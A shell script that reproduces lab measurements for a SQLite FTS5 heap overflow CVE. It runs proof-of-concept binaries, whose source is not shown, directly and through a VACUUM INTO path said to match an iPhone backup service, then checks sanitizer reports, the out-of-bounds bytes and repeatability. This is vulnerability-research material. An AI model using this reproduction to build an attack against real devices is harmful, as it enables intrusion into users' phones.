#!/bin/sh
# Reproduce the CVE-2026-154739 lab measurements (Linux x86_64, SQLite 3.54.0 / 3.55.0).
#
#   WORK=/tmp/cve154739-lab sh build.sh      # once (compiles the binaries)
#   sh run_all.sh                            # runs everything, writes logs/, exit 0 if all checks pass
#
# Nothing here touches an iPhone.  The delivery path exercised is the one of
# BackupAgent2 / backupd: sqlite3_open_v2(READONLY) then `VACUUM main INTO out`
# (src/probe/vacuum_probe.c, mode gen-fts5 + run).
set -u
HERE=$(cd "$(dirname "$0")" && pwd)
WORK=${WORK:-/tmp/cve154739-lab}
LOG="$HERE/logs"
B="$WORK/bin"
mkdir -p "$LOG"
if [ ! -x "$B/vp354_read_asan" ]; then
  echo "[*] binaries missing, running build.sh"
  WORK="$WORK" sh "$HERE/build.sh" || exit 1
fi

fails=0
need() { # file pattern label
  if grep -q -- "$2" "$1" 2>/dev/null; then echo "  OK   $3"; else echo "  FAIL $3 (missing '$2' in $1)"; fails=$((fails+1)); fi
}
nope() { # file pattern label
  if grep -q -- "$2" "$1" 2>/dev/null; then echo "  FAIL $3 (unexpected '$2' in $1)"; fails=$((fails+1)); else echo "  OK   $3"; fi
}
count_is() { # file pattern expected label
  n=$(grep -c -- "$2" "$1" 2>/dev/null)
  if [ "$n" = "$3" ]; then echo "  OK   $4 (count=$n)"; else echo "  FAIL $4 (count=$n, expected $3)"; fails=$((fails+1)); fi
}
export ASAN_OPTIONS=detect_leaks=0

echo "== 1. direct in-memory PoC (public SQL), 3.54.0, ASan"
"$B/poc354_read_asan" > "$LOG/direct354_read_asan.txt" 2>&1; echo "rc=$?" > "$LOG/direct354_read_asan.rc"
need "$LOG/direct354_read_asan.txt" "READ of size 1" "ASan READ reported"
need "$LOG/direct354_read_asan.txt" "sqlite3Fts5GetVarint32" "READ in sqlite3Fts5GetVarint32"
need "$LOG/direct354_read_asan.txt" "0 bytes after 72-byte region" "read just past the 64-byte poslist (+8 header)"
need "$LOG/direct354_read_asan.txt" "fts5ExprNearIsMatch" "READ stack includes fts5ExprNearIsMatch"
"$B/poc354_write_asan" > "$LOG/direct354_write_asan.txt" 2>&1; echo "rc=$?" > "$LOG/direct354_write_asan.rc"
need "$LOG/direct354_write_asan.txt" "WRITE of size 1" "ASan WRITE reported (read checks off)"
need "$LOG/direct354_write_asan.txt" "sqlite3Fts5PutVarint" "WRITE in sqlite3Fts5PutVarint"
need "$LOG/direct354_write_asan.txt" "sqlite3Fts5PoslistSafeAppend" "WRITE stack includes sqlite3Fts5PoslistSafeAppend"
need "$LOG/direct354_write_asan.txt" "0 bytes after 72-byte region" "write just past the 64-byte poslist (+8 header)"

echo "== 2. BackupAgent2-like path: READONLY + VACUUM main INTO, 3.54.0, ASan"
"$B/vp354_read_asan" gen-fts5 "$WORK/poc_v.db" > "$LOG/vacuum354_gen.txt" 2>&1
"$B/vp354_read_asan" run "$WORK/poc_v.db" "$WORK/out_v.db" > "$LOG/vacuum354_read_asan.txt" 2>&1
need "$LOG/vacuum354_read_asan.txt" "READ of size 1" "ASan READ via VACUUM"
need "$LOG/vacuum354_read_asan.txt" "sqlite3RunVacuum" "stack goes through sqlite3RunVacuum"
need "$LOG/vacuum354_read_asan.txt" "fts5ExprNearIsMatch" "stack goes through fts5ExprNearIsMatch"
"$B/vp354_write_asan" gen-fts5 "$WORK/poc_w.db" > "$LOG/vacuum354w_gen.txt" 2>&1
"$B/vp354_write_asan" run "$WORK/poc_w.db" "$WORK/out_w.db" > "$LOG/vacuum354_write_asan.txt" 2>&1
need "$LOG/vacuum354_write_asan.txt" "WRITE of size 1" "ASan WRITE via VACUUM"
need "$LOG/vacuum354_write_asan.txt" "sqlite3RunVacuum" "WRITE stack goes through sqlite3RunVacuum"
need "$LOG/vacuum354_write_asan.txt" "sqlite3Fts5PoslistSafeAppend" "WRITE stack goes through SafeAppend"

echo "== 3. 3.55.0 still vulnerable (CVE says 'through 3.55.0')"
"$B/vp355_read_asan" gen-fts5 "$WORK/poc_v355.db" > "$LOG/vacuum355_gen.txt" 2>&1
"$B/vp355_read_asan" run "$WORK/poc_v355.db" "$WORK/out_v355.db" > "$LOG/vacuum355_read_asan.txt" 2>&1
need "$LOG/vacuum355_read_asan.txt" "READ of size 1" "ASan READ via VACUUM (3.55.0)"

echo "== 4. counter-test: 3.54.0 + pgsz clamp of the upstream fix (65515)"
"$B/vp354fix_asan" gen-fts5 "$WORK/poc_vfix.db" > "$LOG/vacuum354fix_gen.txt" 2>&1
"$B/vp354fix_asan" run "$WORK/poc_vfix.db" "$WORK/out_vfix.db" > "$LOG/vacuum354fix_asan.txt" 2>&1
need "$LOG/vacuum354fix_asan.txt" "rc=0 extended=0" "VACUUM rc=0 with clamp"
nope "$LOG/vacuum354fix_asan.txt" "AddressSanitizer" "no ASan report with clamp"

echo "== 5. traced build (no ASan): extent and bytes of the overflow"
( cd "$WORK" && "$B/poc_trace" > "$LOG/trace_default.out" 2> "$LOG/trace_default.err" )
need "$LOG/trace_default.out" "ROW rowid=2" "ghost rowid=2 returned"
need "$LOG/trace_default.err" "NB_OOB" "NB_OOB logged (default heap bytes)"
need "$LOG/trace_default.err" "nSpace=64" "overflow past a 64-byte poslist buffer"
NB_PAD=00 "$B/poc_trace" > "$LOG/trace_pad00.out" 2> "$LOG/trace_pad00.err"
count_is "$LOG/trace_pad00.err" "over=1" 2 "NB_PAD=00: 1-byte OOB on both phrase buffers"
NB_PAD=be "$B/poc_trace" > "$LOG/trace_padbe.out" 2> "$LOG/trace_padbe.err"
count_is "$LOG/trace_padbe.err" "over=4" 2 "NB_PAD=be: 4-byte OOB on both phrase buffers"
need "$LOG/trace_padbe.err" "oob_bytes=fcfcfd3e" "NB_PAD=be: bytes written past the buffer"

echo "== 6. traced build via VACUUM (default and NB_PAD=be)"
"$B/vp354_trace" gen-fts5 "$WORK/poc_t.db" > /dev/null 2>&1
"$B/vp354_trace" run "$WORK/poc_t.db" "$WORK/out_t.db" > "$LOG/vacuum354_trace.out" 2> "$LOG/vacuum354_trace.err"
need "$LOG/vacuum354_trace.out" "rc=0 extended=0" "VACUUM rc=0 (trace build)"
need "$LOG/vacuum354_trace.err" "NB_OOB" "VACUUM trace: NB_OOB logged"
NB_PAD=be "$B/vp354_trace" run "$WORK/poc_t.db" "$WORK/out_t2.db" > "$LOG/vacuum354_trace_padbe.out" 2> "$LOG/vacuum354_trace_padbe.err"
count_is "$LOG/vacuum354_trace_padbe.err" "over=4" 2 "VACUUM trace NB_PAD=be: 4-byte OOB on both phrases"

echo "== 7. stability: 10 runs each"
: > "$LOG/stability_read.txt"; : > "$LOG/stability_write.txt"; : > "$LOG/stability_trace.txt"
i=1
while [ $i -le 10 ]; do
  "$B/vp354_read_asan" run "$WORK/poc_v.db" "$WORK/out_sr.db" > "$WORK/sr.txt" 2>&1
  echo "run$i rc=$? $(grep -c 'ERROR: AddressSanitizer' "$WORK/sr.txt") $(grep -o 'READ of size 1' "$WORK/sr.txt" | head -1)" >> "$LOG/stability_read.txt"
  "$B/vp354_write_asan" run "$WORK/poc_w.db" "$WORK/out_sw.db" > "$WORK/sw.txt" 2>&1
  echo "run$i rc=$? $(grep -c 'ERROR: AddressSanitizer' "$WORK/sw.txt") $(grep -o 'WRITE of size 1' "$WORK/sw.txt" | head -1)" >> "$LOG/stability_write.txt"
  ( cd "$WORK" && "$B/poc_trace" > /dev/null 2> "$WORK/st.txt" )
  echo "run$i $(grep NB_OOB "$WORK/st.txt" | sed 's/ pOut=[^ ]*//' | tr '\n' '|')" >> "$LOG/stability_trace.txt"
  i=$((i+1))
done
count_is "$LOG/stability_read.txt" "READ of size 1" 10 "READ ASan 10/10"
count_is "$LOG/stability_write.txt" "WRITE of size 1" 10 "WRITE ASan 10/10"
count_is "$LOG/stability_trace.txt" "NB_OOB" 10 "NB_OOB 10/10"

echo
if [ "$fails" = "0" ]; then echo "ALL CHECKS PASSED"; exit 0; else echo "$fails CHECK(S) FAILED"; exit 1; fi
